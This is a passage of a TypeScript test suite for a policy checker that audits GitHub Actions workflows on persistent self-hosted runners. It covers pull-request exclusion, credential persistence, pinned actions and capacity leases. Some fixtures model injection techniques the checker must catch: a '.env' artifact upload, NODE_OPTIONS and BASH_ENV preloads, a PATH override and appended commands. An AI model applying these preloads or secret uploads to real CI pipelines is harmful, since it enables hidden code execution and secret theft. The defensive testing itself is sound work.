        (step.with as Record<string, unknown>).path = '.env';
      },
    ],
    [
      'conditional bypass',
      (step: Record<string, unknown>) => {
        step.if = 'success()';
      },
    ],
    [
      'attempt-colliding artifact name',
      (step: Record<string, unknown>) => {
        (step.with as Record<string, unknown>).name =
          'windows-portable-verification-${' +
          '{ github.run_id }}-${' +
          '{ github.job }}';
      },
    ],
  ])('rejects the Windows evidence upload with %s', (_name, mutate) => {
    expect(
      persistentRunnerPolicyFindings(windowsPrWorkflowFixture(mutate)),
    ).toContainEqual({
      file: '.github/workflows/windows-pr-verification.yml',
      jobId: 'windows-pr-portable',
      message:
        'base-controlled PR workflows must not add unreviewed custom actions or reusable execution',
    });
  });

  test('rejects the Windows evidence upload contract in another workflow', () => {
    const [workflow] = windowsPrWorkflowFixture();
    expect(
      persistentRunnerPolicyFindings([
        { ...workflow, file: '.github/workflows/desktop-rust.yml' },
      ]),
    ).toContainEqual({
      file: '.github/workflows/desktop-rust.yml',
      jobId: 'windows-pr-portable',
      message:
        'base-controlled PR workflows must not add unreviewed custom actions or reusable execution',
    });
  });

  test.each([
    { with: { install: true } },
    { with: undefined },
    { with: { version: 'latest' } },
    { uses: 'pnpm/setup@v2' },
    { env: { NODE_OPTIONS: '--require=./candidate.js' } },
  ])('rejects changing the pinned pnpm bootstrap contract: %j', (mutation) => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiFixture((forkSmoke) => {
          const setup = (
            forkSmoke.steps as Array<Record<string, unknown>>
          ).find((step) => step.name === 'Setup pinned pnpm');
          if (!setup) throw new Error('Expected pinned pnpm bootstrap.');
          Object.assign(setup, mutation);
        }),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fork-smoke',
      message:
        'pull_request_target router jobs must not add unreviewed custom actions',
    });
  });

  test('rejects setup-node remote caching on a persistent self-hosted job', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/ci.yml',
        document: {
          jobs: {
            fast: {
              'runs-on': ['self-hosted', 'macOS'],
              if: "github.event_name != 'pull_request'",
              steps: [
                {
                  uses: 'actions/setup-node@full-sha',
                  with: { cache: 'npm' },
                },
              ],
            },
          },
        },
      },
    ]);
    expect(findings).toEqual([
      expect.objectContaining({
        file: '.github/workflows/ci.yml',
        jobId: 'fast',
      }),
    ]);
  });

  test('allows runner-local npm caching and leaves hosted jobs unchanged', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/ci.yml',
        document: {
          jobs: {
            selfHosted: {
              'runs-on': ['self-hosted', 'macOS'],
              if: "github.event_name != 'pull_request'",
              steps: [{ uses: 'actions/setup-node@full-sha' }],
            },
            hosted: {
              'runs-on': 'ubuntu-latest',
              steps: [
                {
                  uses: 'actions/setup-node@full-sha',
                  with: { cache: 'npm' },
                },
              ],
            },
          },
        },
      },
    ]);
    expect(findings).toEqual([]);
  });

  test('allows the explicit guarded continuation that still skips pull requests', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/ci.yml',
        document: {
          jobs: {
            fullRegression: {
              'runs-on': ['self-hosted', 'macOS'],
              if: `\${{ always() && !cancelled() && github.event_name != 'pull_request' }}`,
              steps: [],
            },
          },
        },
      },
    ]);

    expect(findings).toEqual([]);
  });

  test('allows additional conjunctive routing only after the PR exclusion', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/ci.yml',
        document: {
          jobs: {
            classified: {
              'runs-on': ['self-hosted', 'macOS'],
              if: "github.event_name != 'pull_request' && needs.classify.outputs.heavy == 'true'",
              steps: [],
            },
          },
        },
      },
    ]);

    expect(findings).toEqual([]);
  });

  test.each([
    `\${{ always() && !cancelled() }}`,
    `\${{ always() && !cancelled() && github.event_name == 'push' }}`,
    "github.event_name != 'pull_request' || true",
  ])(
    'rejects a continuation expression without an explicit PR exclusion',
    (ifCondition) => {
      const findings = persistentRunnerPolicyFindings([
        {
          file: '.github/workflows/ci.yml',
          document: {
            jobs: {
              unsafeContinuation: {
                'runs-on': ['self-hosted', 'macOS'],
                if: ifCondition,
                steps: [],
              },
            },
          },
        },
      ]);

      expect(findings).toEqual([
        expect.objectContaining({
          file: '.github/workflows/ci.yml',
          jobId: 'unsafeContinuation',
          message:
            'persistent self-hosted jobs must skip automatic pull_request execution',
        }),
      ]);
    },
  );

  test('recognizes runner-group objects and fails closed on unknown expressions', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/group.yml',
        document: {
          jobs: {
            grouped: {
              'runs-on': { group: 'Kontour Build Fleet' },
              if: "github.event_name != 'pull_request'",
              steps: [
                {
                  uses: 'actions/setup-node@full-sha',
                  with: { cache: 'npm' },
                },
              ],
            },
            unknown: {
              'runs-on': '$' + '{{ inputs.runner }}',
              steps: [],
            },
          },
        },
      },
    ]);
    expect(findings.map(({ jobId }) => jobId)).toEqual(['grouped', 'unknown']);
  });

  test('rejects automatic PR execution and retained checkout credentials', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/unsafe.yml',
        document: {
          jobs: {
            unsafe: {
              'runs-on': ['self-hosted', 'macOS'],
              steps: [{ uses: 'actions/checkout@full-sha' }],
            },
          },
        },
      },
    ]);
    expect(findings.map(({ message }) => message)).toEqual([
      expect.stringContaining('skip automatic pull_request'),
      expect.stringContaining('persist-credentials'),
    ]);
  });

  test('does not let a hosted matrix base hide a self-hosted include', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/matrix.yml',
        document: {
          jobs: {
            mixed: {
              'runs-on': '$' + '{{ matrix.runner }}',
              strategy: {
                matrix: {
                  runner: ['ubuntu-latest'],
                  include: [{ runner: ['self-hosted', 'Linux'] }],
                },
              },
              steps: [{ uses: 'actions/checkout@full-sha' }],
            },
          },
        },
      },
    ]);
    expect(findings.map(({ message }) => message)).toEqual([
      expect.stringContaining('skip automatic pull_request'),
      expect.stringContaining('persist-credentials'),
      'persistent Linux jobs must target an exclusive heavy-host or fast-feedback listener',
    ]);
  });

  test('rejects custom labels that only resemble hosted images', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/custom.yml',
        document: {
          jobs: {
            custom: { 'runs-on': 'ubuntu-private', steps: [] },
          },
        },
      },
    ]);
    expect(findings).toEqual([
      expect.objectContaining({
        jobId: 'custom',
        message: expect.stringContaining('unresolved'),
      }),
    ]);
  });

  test('recognizes the standard hosted macOS 26 image', () => {
    expect(
      persistentRunnerPolicyFindings([
        {
          file: '.github/workflows/ios.yml',
          document: {
            jobs: {
              ios: { 'runs-on': 'macos-26', steps: [] },
            },
          },
        },
      ]),
    ).toEqual([]);
  });

  test('requires physical-host capacity coordination on desktop-win jobs', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/ci.yml',
        document: {
          jobs: {
            fast: {
              'runs-on': [
                'self-hosted',
                'Linux',
                'kontour-linux',
                'heavy-host',
              ],
              if: "github.event_name != 'pull_request'",
              steps: [],
            },
          },
        },
      },
    ]);
    expect(findings).toEqual([
      expect.objectContaining({
        jobId: 'fast',
        message: expect.stringContaining('shared physical-host capacity'),
      }),
    ]);
  });

  test('rejects an unreviewed capacity-action revision and missing explicit inputs', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/ci.yml',
        document: {
          jobs: {
            fast: {
              'runs-on': [
                'self-hosted',
                'Linux',
                'kontour-linux',
                'heavy-host',
              ],
              if: "github.event_name != 'pull_request'",
              'timeout-minutes': 90,
              steps: [
                {
                  uses: 'kontourai/.github/actions/physical-host-capacity@0000000000000000000000000000000000000000',
                  with: { 'host-id': 'desktop-win' },
                },
              ],
            },
          },
        },
      },
    ]);
    expect(findings.map(({ message }) => message)).toEqual([
      expect.stringContaining(
        `reviewed action commit ${REVIEWED_PHYSICAL_HOST_CAPACITY_ACTION_SHA}`,
      ),
      expect.stringContaining(
        'coordination-root, capacity-units, lease-weight, timeout-seconds, owner-lifetime-seconds',
      ),
      expect.stringContaining('owner-lifetime-seconds: 7800'),
    ]);
  });

  test('accepts an immutable capacity action with the complete contract', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/ci.yml',
        document: {
          jobs: {
            fast: {
              'runs-on': [
                'self-hosted',
                'Linux',
                'kontour-linux',
                'heavy-host',
              ],
              if: "github.event_name != 'pull_request'",
              'timeout-minutes': 90,
              steps: [
                {
                  uses: `kontourai/.github/actions/physical-host-capacity@${REVIEWED_PHYSICAL_HOST_CAPACITY_ACTION_SHA}`,
                  with: {
                    'coordination-root': '/mnt/e/kontour-runner-capacity',
                    'host-id': 'desktop-win',
                    'capacity-units': 10,
                    'lease-weight': 8,
                    'timeout-seconds': 600,
                    'owner-lifetime-seconds': 7800,
                  },
                },
              ],
            },
          },
        },
      },
    ]);
    expect(findings).toEqual([]);
  });

  test('rejects work before physical-host capacity admission', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/ci.yml',
        document: {
          jobs: {
            fast: {
              'runs-on': [
                'self-hosted',
                'Linux',
                'kontour-linux',
                'heavy-host',
              ],
              if: "github.event_name != 'pull_request'",
              'timeout-minutes': 90,
              steps: [
                {
                  uses: 'actions/checkout@reviewed',
                  with: { 'persist-credentials': false },
                },
                {
                  uses: 'kontourai/.github/actions/runner-preflight@reviewed',
                },
                { uses: 'actions/setup-node@reviewed' },
                { run: 'npm run dependencies:ci' },
                {
                  uses: `kontourai/.github/actions/physical-host-capacity@${REVIEWED_PHYSICAL_HOST_CAPACITY_ACTION_SHA}`,
                  with: {
                    'coordination-root': '/mnt/e/kontour-runner-capacity',
                    'host-id': 'desktop-win',
                    'capacity-units': 10,
                    'lease-weight': 8,
                    'timeout-seconds': 600,
                    'owner-lifetime-seconds': 7800,
                  },
                },
              ],
            },
          },
        },
      },
    ]);

    expect(findings.map(({ message }) => message)).toEqual([
      'physical-host-capacity must run before every step except checkout, setup-node, runner-preflight, and the exact Nightly rebuild-index prevalidation',
    ]);
  });

  test('permits only the exact pure Nightly rebuild-index prevalidation before capacity', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/nightly.yml',
        document: {
          jobs: {
            nightly: {
              'runs-on': [
                'self-hosted',
                'Linux',
                'kontour-linux',
                'heavy-host',
              ],
              if: "github.event_name != 'pull_request'",
              'timeout-minutes': 90,
              env: {
                GCP_PLAY_WORKLOAD_IDENTITY_PROVIDER:
                  '${' + '{ vars.GCP_PLAY_WORKLOAD_IDENTITY_PROVIDER }}',
                GCP_PLAY_SERVICE_ACCOUNT:
                  '${' + '{ vars.GCP_PLAY_SERVICE_ACCOUNT }}',
                ANDROID_UPLOAD_KEY_ALIAS:
                  '${' + '{ vars.ANDROID_UPLOAD_KEY_ALIAS }}',
                ANDROID_UPLOAD_CERT_SHA256:
                  '${' + '{ vars.ANDROID_UPLOAD_CERT_SHA256 }}',
                ANDROID_BUILD_TOOLS_VERSION: '36.0.0',
              },
              steps: [
                {
                  name: 'Validate requested Nightly rebuild index',
                  env: {
                    NIGHTLY_REBUILD_INDEX: '${' + '{ inputs.rebuild_index }}',
                  },
                  shell: 'bash',
                  run: [
                    "node --input-type=module -e '",
                    '  import { parseNightlyRebuildIndex } from "./scripts/lib/nightly-build-identity.mjs";',
                    '  parseNightlyRebuildIndex(process.env.NIGHTLY_REBUILD_INDEX);',
                    "'",
                    '',
                  ].join('\n'),
                },
                {
                  uses: `kontourai/.github/actions/physical-host-capacity@${REVIEWED_PHYSICAL_HOST_CAPACITY_ACTION_SHA}`,
                  with: {
                    'coordination-root': '/mnt/e/kontour-runner-capacity',
                    'host-id': 'desktop-win',
                    'capacity-units': 10,
                    'lease-weight': 9,
                    'timeout-seconds': 600,
                    'owner-lifetime-seconds': 7800,
                  },
                },
              ],
            },
          },
        },
      },
    ]);
    expect(findings).toEqual([]);
  });

  test.each([
    [
      'an appended command',
      (step: Record<string, unknown>) => {
        step.run = `${step.run}\nnpm ci`;
      },
    ],
    [
      'a comment-only parser reference',
      (step: Record<string, unknown>) => {
        step.run = '# parseNightlyRebuildIndex NIGHTLY_REBUILD_INDEX\nnpm ci';
      },
    ],
    [
      'an overridden input environment',
      (step: Record<string, unknown>) => {
        step.env = { NIGHTLY_REBUILD_INDEX: 'true' };
      },
    ],
  ])('rejects Nightly prevalidation with %s', (_name, mutate) => {
    const document = persistentNightlyCapacityDocument();
    const validation = document.jobs.nightly.steps.find(
      (step) => step.name === 'Validate requested Nightly rebuild index',
    );
    if (!validation)
      throw new Error('Expected the Nightly prevalidation step.');
    mutate(validation);

    expect(
      persistentRunnerPolicyFindings([
        { file: '.github/workflows/nightly.yml', document },
      ]).map(({ message }) => message),
    ).toContain(
      'physical-host-capacity must run before every step except checkout, setup-node, runner-preflight, and the exact Nightly rebuild-index prevalidation',
    );
  });

  test('rejects the exact prevalidation shape outside the Nightly job', () => {
    const document = persistentNightlyCapacityDocument();

    expect(
      persistentRunnerPolicyFindings([
        { file: '.github/workflows/other.yml', document },
      ]).map(({ message }) => message),
    ).toContain(
      'physical-host-capacity must run before every step except checkout, setup-node, runner-preflight, and the exact Nightly rebuild-index prevalidation',
    );
  });

  test.each([
    [
      'a workflow NODE_OPTIONS preload',
      (document: MutableNightlyWorkflow) => {
        document.env = { NODE_OPTIONS: '--import=./early-work.mjs' };
      },
    ],
    [
      'a job BASH_ENV preload',
      (document: MutableNightlyWorkflow) => {
        document.jobs.nightly.env.BASH_ENV = './early-work.sh';
      },
    ],
    [
      'a job PATH override',
      (document: MutableNightlyWorkflow) => {
        document.jobs.nightly.env.PATH = '/tmp/early-work';
      },
    ],
    [
      'a workflow run working-directory default',
      (document: MutableNightlyWorkflow) => {
        document.defaults = { run: { 'working-directory': '/tmp' } };
      },
    ],
    [
      'a job run working-directory default',
      (document: MutableNightlyWorkflow) => {
        document.jobs.nightly.defaults = {
          run: { 'working-directory': '/tmp' },
        };
      },
    ],
  ])(
    'rejects inherited Nightly prevalidation context with %s',
    (_name, mutate) => {
      const document = persistentNightlyCapacityDocument();
      mutate(document);

      expect(
        persistentRunnerPolicyFindings([
          { file: '.github/workflows/nightly.yml', document },
        ]).map(({ message }) => message),
      ).toContain(
        'physical-host-capacity must run before every step except checkout, setup-node, runner-preflight, and the exact Nightly rebuild-index prevalidation',
      );
    },
  );

  test('requires a bounded timeout and shared owner lifetime for direct capacity jobs', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/ci.yml',
        document: {
          jobs: {
            fast: {
              'runs-on': [
                'self-hosted',
                'Linux',
                'kontour-linux',
                'heavy-host',
              ],
              if: "github.event_name != 'pull_request'",
              'timeout-minutes': 126,
              steps: [
                {
                  uses: `kontourai/.github/actions/physical-host-capacity@${REVIEWED_PHYSICAL_HOST_CAPACITY_ACTION_SHA}`,
                  with: {
                    'coordination-root': '/mnt/e/kontour-runner-capacity',
                    'host-id': 'desktop-win',
                    'capacity-units': 10,
                    'lease-weight': 8,
                    'timeout-seconds': 600,
                    'owner-lifetime-seconds': 5999,
                  },
                },
              ],
            },
          },
        },
      },
    ]);
    expect(findings.map(({ message }) => message)).toEqual([
      'physical-host-capacity must set owner-lifetime-seconds: 7800',
      'physical-host-capacity jobs must set timeout-minutes from 1 through 125',
    ]);
  });

  test('accepts the exact shared lifetime at the no-heartbeat deadline boundary', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/interactive-workspace-performance.yml',
        document: {
          jobs: {
            'one-hour-collaboration-reference': {
              'runs-on': [
                'self-hosted',
                'Windows',
                'X64',
                'kontour-windows',
                'native',
              ],
              if: "github.event_name != 'pull_request'",
              'timeout-minutes': 125,
              steps: [
                {
                  uses: `kontourai/.github/actions/physical-host-capacity@${REVIEWED_PHYSICAL_HOST_CAPACITY_ACTION_SHA}`,
                  with: {
                    'coordination-root': 'E:\\kontour-runner-capacity',
                    'host-id': 'desktop-win',
                    'capacity-units': 10,
                    'lease-weight': 6,
                    'timeout-seconds': 600,
                    'owner-lifetime-seconds': 7800,
                  },
                },
              ],
            },
          },
        },
      },
    ]);

    expect(findings).toEqual([]);
  });

  test('reserves exactly one desktop-win unit for ci.yml fast-checks', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/ci.yml',
        document: {
          jobs: {
            'fast-checks': {
              'runs-on': ['self-hosted', 'Linux', 'X64', 'fast-feedback'],
              if: SAME_REPOSITORY_FAST_CHECKS_CONDITION,
              'timeout-minutes': FAST_CHECKS_JOB_TIMEOUT_MINUTES,
              steps: [
                {
                  uses: `kontourai/.github/actions/physical-host-capacity@${REVIEWED_PHYSICAL_HOST_CAPACITY_ACTION_SHA}`,
                  with: {
                    'coordination-root': '/mnt/e/kontour-runner-capacity',
                    'host-id': 'desktop-win',
                    'capacity-units': 10,
                    'lease-weight': 4,
                    'timeout-seconds': 300,
                    'owner-lifetime-seconds': 7800,
                  },
                },
              ],
            },
          },
        },
      },
    ]);

    expect(findings.map(({ message }) => message)).toEqual([
      'ci.yml fast-checks must reserve exactly 1 physical-host capacity unit',
    ]);
  });

  test('rejects a fifteen-minute fast-checks job even when a step advertises forty-five minutes', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/ci.yml',
        document: {
          jobs: {
            'fast-checks': {
              'runs-on': ['self-hosted', 'Linux', 'X64', 'fast-feedback'],
              if: SAME_REPOSITORY_FAST_CHECKS_CONDITION,
              'timeout-minutes': 15,
              steps: [
                {
                  uses: `kontourai/.github/actions/physical-host-capacity@${REVIEWED_PHYSICAL_HOST_CAPACITY_ACTION_SHA}`,
                  with: {
                    'coordination-root': '/mnt/e/kontour-runner-capacity',
                    'host-id': 'desktop-win',
                    'capacity-units': 10,
                    'lease-weight': 1,
                    'timeout-seconds': 300,
                    'owner-lifetime-seconds': 7800,
                  },
                },
                { name: 'Longer step cannot widen job', 'timeout-minutes': 45 },
              ],
            },
          },
        },
      },
    ]);
    expect(findings).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fast-checks',
      message: `ci.yml fast-checks must set timeout-minutes: ${FAST_CHECKS_JOB_TIMEOUT_MINUTES}`,
    });
  });

  test('caps every other desktop-win capacity reservation at nine units', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/ci.yml',
        document: {
          jobs: {
            heavy: {
              'runs-on': [
                'self-hosted',
                'Linux',
                'X64',
                'kontour-linux',
                'heavy-host',
              ],
              if: "github.event_name != 'pull_request'",
              'timeout-minutes': 90,
              steps: [
                {
                  uses: `kontourai/.github/actions/physical-host-capacity@${REVIEWED_PHYSICAL_HOST_CAPACITY_ACTION_SHA}`,
                  with: {
                    'coordination-root': '/mnt/e/kontour-runner-capacity',
                    'host-id': 'desktop-win',
                    'capacity-units': 10,
                    'lease-weight': 10,
                    'timeout-seconds': 600,
                    'owner-lifetime-seconds': 7800,
                  },
                },
              ],
            },
          },
        },
      },
      {
        file: '.github/workflows/secret-scan.yml',
        document: {
          jobs: {
            scan: {
              uses: REVIEWED_CAPACITY_REUSABLE_WORKFLOW_REF,
              if: "github.event_name != 'pull_request'",
              with: {
                runner:
                  '["self-hosted","Linux","X64","kontour-linux","heavy-host"]',
                'capacity-coordination-root': '/mnt/e/kontour-runner-capacity',
                'capacity-host-id': 'desktop-win',
                'capacity-lease-weight': 10,
                'capacity-owner-lifetime-seconds': 7800,
              },
            },
          },
        },
      },
    ]);

    expect(findings.map(({ message }) => message)).toEqual([
      'desktop-win capacity reservations other than ci.yml fast-checks must use a literal lease-weight from 1 through 9',
      'desktop-win capacity reservations other than ci.yml fast-checks must use a literal lease-weight from 1 through 9',
    ]);
  });

  test('requires reusable capacity callers to pin and pass through shared ownership', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/secret-scan.yml',
        document: {
          jobs: {
            scan: {
              uses: 'kontourai/.github/.github/workflows/secret-scan.yml@0000000000000000000000000000000000000000',
              with: {
                'capacity-coordination-root': '/mnt/e/kontour-runner-capacity',
                'capacity-owner-lifetime-seconds': 5999,
              },
            },
          },
        },
      },
    ]);
    expect(findings.map(({ message }) => message)).toEqual([
      'reusable capacity callers must use reviewed workflow commit 02f40a67901a79ce4004c44d91e350b93782644c',
      'reusable capacity callers must set capacity-owner-lifetime-seconds: 7800',
      'reusable capacity runner must be a literal JSON array of runner labels',
    ]);
  });

  test('fails closed when reusable capacity routing is dynamic', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/secret-scan.yml',
        document: {
          jobs: {
            scan: {
              uses: REVIEWED_CAPACITY_REUSABLE_WORKFLOW_REF,
              if: "github.event_name != 'pull_request'",
              with: {
                runner: '$' + '{{ vars.SECRET_SCAN_RUNNER }}',
                'capacity-coordination-root': '/mnt/e/kontour-runner-capacity',
                'capacity-owner-lifetime-seconds': 7800,
              },
            },
          },
        },
      },
    ]);

    expect(findings.map(({ message }) => message)).toEqual([
      'reusable capacity runner must be a literal JSON array of runner labels',
    ]);
  });

  test('rejects a reusable workflow routed to a persistent runner without a pull-request exclusion', () => {
    const nonConformantWorkflow = {
      file: '.github/workflows/non-conformant-reusable.yml',
      document: {
        jobs: {
          heavy: {
            uses: REVIEWED_CAPACITY_REUSABLE_WORKFLOW_REF,
            with: {
              runner:
                '["self-hosted","Linux","X64","kontour-linux","heavy-host"]',
              'capacity-coordination-root': '/mnt/e/kontour-runner-capacity',
              'capacity-host-id': 'desktop-win',
              'capacity-lease-weight': 9,
              'capacity-owner-lifetime-seconds': 7800,
            },
          },
        },
      },
    };

    expect(
      persistentRunnerPolicyFindings([nonConformantWorkflow]),
    ).toContainEqual({
      file: '.github/workflows/non-conformant-reusable.yml',
      jobId: 'heavy',
      message:
        'persistent self-hosted reusable-workflow jobs must skip automatic pull_request execution',
    });
  });

  test('allows a reusable persistent workflow with the exact pull-request exclusion', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/secret-scan.yml',
        document: {
          jobs: {
            scan: {
              uses: REVIEWED_CAPACITY_REUSABLE_WORKFLOW_REF,
              if: "github.event_name != 'pull_request'",
              with: {
                runner:
                  '["self-hosted","Linux","X64","kontour-linux","heavy-host"]',
                'capacity-coordination-root': '/mnt/e/kontour-runner-capacity',
                'capacity-host-id': 'desktop-win',
                'capacity-lease-weight': 9,
                'capacity-owner-lifetime-seconds': 7800,
              },
            },
          },
        },
      },
    ]);

    expect(findings).toEqual([]);
  });

  test('rejects broad persistent Linux routing that can consume the fast lane', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/broad.yml',
        document: {
          jobs: {
            broad: {
              'runs-on': ['self-hosted', 'Linux'],
              if: "github.event_name != 'pull_request'",
              steps: [],
            },
          },
        },
      },
    ]);

    expect(findings.map(({ message }) => message)).toEqual([
      'persistent Linux jobs must target an exclusive heavy-host or fast-feedback listener',
    ]);
  });

  test('partitions the dedicated fast listener from leased Linux heavy work', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/ci.yml',
        document: {
          jobs: {
            'fast-checks': {
              'runs-on': ['self-hosted', 'Linux', 'X64', 'kontour-linux'],
              if: SAME_REPOSITORY_FAST_CHECKS_CONDITION,
              'timeout-minutes': FAST_CHECKS_JOB_TIMEOUT_MINUTES,
              steps: [],
            },
            heavy: {
              'runs-on': ['self-hosted', 'Linux', 'X64', 'kontour-linux'],
              if: "github.event_name != 'pull_request'",
              'timeout-minutes': 90,
              steps: [
                {
                  uses: `kontourai/.github/actions/physical-host-capacity@${REVIEWED_PHYSICAL_HOST_CAPACITY_ACTION_SHA}`,
                  with: {
                    'coordination-root': '/mnt/e/kontour-runner-capacity',
                    'host-id': 'desktop-win',
                    'capacity-units': 10,
                    'lease-weight': 9,
                    'timeout-seconds': 600,
                    'owner-lifetime-seconds': 7800,
                  },
                },
              ],
            },
          },
        },
      },
    ]);

    expect(findings.map(({ message }) => message)).toEqual([
      'desktop-win jobs must reserve shared physical-host capacity',
      'ci.yml fast-checks must target the dedicated fast-feedback listener',
      'ci.yml fast-checks must retain physical-host capacity coordination',
      'persistent Linux jobs must target an exclusive heavy-host or fast-feedback listener',
    ]);
  });

  test('keeps reusable Linux capacity callers off the fast listener', () => {
    const findings = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/secret-scan.yml',
        document: {
          jobs: {
            scan: {
              uses: REVIEWED_CAPACITY_REUSABLE_WORKFLOW_REF,
              if: "github.event_name != 'pull_request'",
              with: {
                runner: '["self-hosted","Linux","X64","fast-feedback"]',
                'capacity-coordination-root': '/mnt/e/kontour-runner-capacity',
                'capacity-owner-lifetime-seconds': 7800,
              },
            },
          },
        },
      },
    ]);

    expect(findings.map(({ message }) => message)).toEqual([
      'fast-feedback is reserved for ci.yml fast-checks only',
      'leased Linux jobs must target the heavy-host listener, not shared feedback capacity',
    ]);
  });

  test('permits only the exact terminal-owner recovery action to bypass its own capacity deadlock', () => {
    const recoveryJob = {
      'runs-on': ['self-hosted', 'Linux', 'X64', 'kontour-linux', 'heavy-host'],
      if: "github.event_name != 'pull_request' && inputs.runner == 'linux'",
      'timeout-minutes': 5,
      steps: [
        {
          uses: 'kontourai/.github/actions/recover-terminal-capacity-owner@563effe7ec559c6f4fcc6c80b3532acb71d86373',
          with: { 'owner-lifetime-seconds': 7800 },
        },
      ],
    };
    const accepted = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/recover-terminal-capacity-owner.yml',
        document: { jobs: { 'recover-linux': recoveryJob } },
      },
    ]);
    expect(accepted).toEqual([]);

    const mismatchedLifetime = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/recover-terminal-capacity-owner.yml',
        document: {
          jobs: {
            'recover-linux': {
              ...recoveryJob,
              steps: [
                {
                  ...recoveryJob.steps[0],
                  with: { 'owner-lifetime-seconds': 6000 },
                },
              ],
            },
          },
        },
      },
    ]);
    expect(mismatchedLifetime.map(({ message }) => message)).toContain(
      'terminal capacity recovery must set owner-lifetime-seconds: 7800',
    );

    const widened = persistentRunnerPolicyFindings([
      {
        file: '.github/workflows/recover-terminal-capacity-owner.yml',
        document: {
          jobs: {
            'recover-linux': {
              ...recoveryJob,
              steps: [{ run: 'whoami' }, ...recoveryJob.steps],
            },
          },
        },
      },
    ]);
    expect(widened.map(({ message }) => message)).toContain(
      'desktop-win jobs must reserve shared physical-host capacity',
    );
  });

  // station#1648. The flag apt-installs system libraries as root and the
  // fleet's runner account has no passwordless sudo, so on these runners it
  // can only fail. These cases mutate the REAL checked-in workflow rather
  // than a synthetic fixture, so they prove the finding fires where the
  // regression would actually be written.
  describe('playwright --with-deps on a persistent runner', () => {
    const withDepsMessage =
      'persistent self-hosted steps must not pass --with-deps to playwright install: the fleet runner account has no passwordless sudo, so it can only fail. Install the system libraries on the runner image, and use scripts/install-playwright-browsers.mjs here';

    function extendedWorkflow() {
      const workflow = readWorkflowDocuments().find(
        ({ file }) => file === '.github/workflows/ci-extended.yml',
      );
      if (!workflow)
        throw new Error('Expected the checked-in ci-extended workflow.');
      return {
        file: workflow.file,
        document: structuredClone(workflow.document) as {
          jobs: Record<string, { steps: ParsedWorkflowStep[] }>;
        },
      };
    }

    function installStep(document: {
      jobs: Record<string, { steps: ParsedWorkflowStep[] }>;
    }) {
      const step = document.jobs['playwright-full'].steps.find(
        ({ name }) => name === 'Install Playwright browsers',
      );
      if (!step)
        throw new Error(
          "Expected playwright-full's Install Playwright browsers step.",
        );
      return step;
    }

    // The negative direction. Without this, every assertion below could pass
    // against a tree that emits the finding unconditionally.
    test('the checked-in corpus is clean', () => {
      expect(
        persistentRunnerPolicyFindings(readWorkflowDocuments()).map(
          ({ message }) => message,
        ),
      ).not.toContain(withDepsMessage);
      // Non-vacuity: the step this policy guards is really there to be read,
      // and really does invoke the install script.
      const { document } = extendedWorkflow();
      expect(installStep(document).run).toContain(
        'node scripts/install-playwright-browsers.mjs chromium',
      );
      expect(installStep(document).run).not.toContain('--with-deps');
    });

    test('rejects the flag re-added to the real install step', () => {
      const { file, document } = extendedWorkflow();
      const step = installStep(document);
      step.run = `${String(step.run).trimEnd()} --with-deps\n`;

      expect(
        persistentRunnerPolicyFindings([{ file, document }]).map(
          ({ message }) => message,
        ),
      ).toContain(withDepsMessage);
    });

    // The failure mode this repo has been bitten by: a text scan over
    // workflow YAML cannot see a folded scalar, and passes. The gate reads
    // the PARSED run string, so the fold is resolved before it looks.
    test('sees the flag through a folded scalar a text scan would miss', () => {
      const source = [
        'jobs:',
        '  playwright-full:',
        '    runs-on: [self-hosted, Linux, X64, kontour-linux]',
        "    if: github.event_name != 'pull_request'",
        '    steps:',
        '      - name: Install Playwright browsers',
        '        run: >-',
        '          npx playwright install chromium',
        '          --with-deps',
      ].join('\n');
      // Proof the fold is what hides it: no single line of the source carries
      // the whole command, which is exactly why a line-oriented scan for
      // `playwright install chromium --with-deps` reads this file as clean.
      expect(
        source
          .split('\n')
          .some((line) => line.includes('install chromium --with-deps')),
      ).toBe(false);

      const document = load(source) as {
        jobs: Record<string, { steps: ParsedWorkflowStep[] }>;
      };
      expect(document.jobs['playwright-full'].steps[0].run).toContain(
        'install chromium --with-deps',
      );
      expect(
        persistentRunnerPolicyFindings([
          { file: '.github/workflows/folded.yml', document },
        ]).map(({ message }) => message),
      ).toContain(withDepsMessage);
    });

    // The false-positive control. Built from a synthetic step rather than the
    // real one on purpose: derived from the checked-in workflow, this case
    // would also red the moment the real step gained the flag, which is a
    // different fault entirely and would make this control unreadable.
    test('a whole-line shell comment naming the flag is inert', () => {
      const file = '.github/workflows/commented.yml';
      const document = {
        jobs: {
          'playwright-full': {
            'runs-on': ['self-hosted', 'Linux', 'X64', 'kontour-linux'],
            if: "github.event_name != 'pull_request'",
            steps: [
              {
